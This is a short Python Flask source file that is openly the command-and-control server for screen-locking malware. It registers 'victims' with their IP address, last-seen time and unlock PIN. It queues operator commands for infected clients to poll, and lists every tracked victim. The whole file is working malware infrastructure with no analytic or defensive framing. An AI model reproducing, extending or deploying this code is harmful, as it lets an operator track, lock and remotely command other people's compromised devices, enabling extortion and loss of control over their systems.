from flask import Flask, request, jsonify
from flask_cors import CORS
import json
import time
from datetime import datetime
import os

app = Flask(__name__)
CORS(app)

victims = {}
command_queue = {}

@app.route('/')
def index():
    return jsonify({"status": "Lock Server Online", "active_victims": len(victims)})

@app.route('/register', methods=['POST'])
def register():
    data = request.json
    victim_id = data.get('victim_id')
    if victim_id:
        victims[victim_id] = {
            'ip': request.remote_addr,
            'last_seen': datetime.now().strftime('%H:%M:%S'),
            'pin': data.get('pin', '7780')
        }
        
        if victim_id in command_queue and command_queue[victim_id]:
            cmd = command_queue[victim_id].pop(0)
            return jsonify({'command': cmd.get('cmd'), 'value': cmd.get('value')})
    return jsonify({'command': None})

@app.route('/poll')
def poll():
    victim_id = request.args.get('victim_id')
    if victim_id and victim_id in command_queue and command_queue[victim_id]:
        cmd = command_queue[victim_id].pop(0)
        return jsonify({'command': cmd.get('cmd'), 'value': cmd.get('value')})
    return jsonify({'command': None})

@app.route('/command', methods=['POST'])
def send_command():
    data = request.json
    victim_id = data.get('victim_id')
    cmd = data.get('command')
    value = data.get('value')
    
    if victim_id and cmd:
        if victim_id not in command_queue:
            command_queue[victim_id] = []
        command_queue[victim_id].append({'cmd': cmd, 'value': value})
        return jsonify({'status': 'sent', 'command': cmd})
    return jsonify({'status': 'error'})

@app.route('/victims')
def list_victims():
    return jsonify(victims)

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port)